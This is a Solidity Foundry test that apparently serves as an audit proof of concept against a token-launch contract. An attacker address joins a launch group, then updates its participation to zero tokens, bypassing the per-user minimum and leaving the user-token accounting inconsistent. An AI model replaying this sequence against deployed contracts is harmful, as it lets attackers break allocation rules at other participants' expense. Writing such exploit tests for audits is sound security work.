// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import {Launch} from "../../src/Launch.sol";
import {
    CurrencyConfig,
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationRequest,
    UpdateParticipationRequest
} from "../../src/Types.sol";

contract Exploit_259_L02_r3 is ExhibitHarness {
    function _createCustomGroup() internal returns (bytes32 groupId) {
        groupId = keccak256("customGroup");
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _fundAttacker(address attacker) internal {
        vm.startPrank(user1);
        currency.transfer(attacker, 200 * 10 ** launch.tokenDecimals());
        vm.stopPrank();
    }

    function _participateAsAttacker(bytes32 groupId, address attacker, bytes32 userId, bytes32 partId) internal {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), 100 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateToZero(bytes32 groupId, address attacker, bytes32 userId, bytes32 prevId, bytes32 newId)
        internal
        returns (bool ok)
    {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 0,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        ok = _bypass(
            "updateParticipation below minTokenAmountPerUser",
            address(launch),
            abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 groupId = _createCustomGroup();
        _fundAttacker(attacker);

        bytes32 userId = keccak256("attackerUser");
        bytes32 prevId = keccak256("prevPart");
        bytes32 newId = keccak256("newPart");

        _participateAsAttacker(groupId, attacker, userId, prevId);
        bool ok = _updateToZero(groupId, attacker, userId, prevId, newId);
        assertTrue(ok, "bypass failed");
        assertEq(launch.getParticipationInfo(newId).tokenAmount, 0, "tokenAmount should be 0");
        assertEq(
            launch.getUserTokensByLaunchGroup(groupId, userId),
            900 * 10 ** launch.tokenDecimals(),
            "userTokens should be 900e18"
        );
    }
}

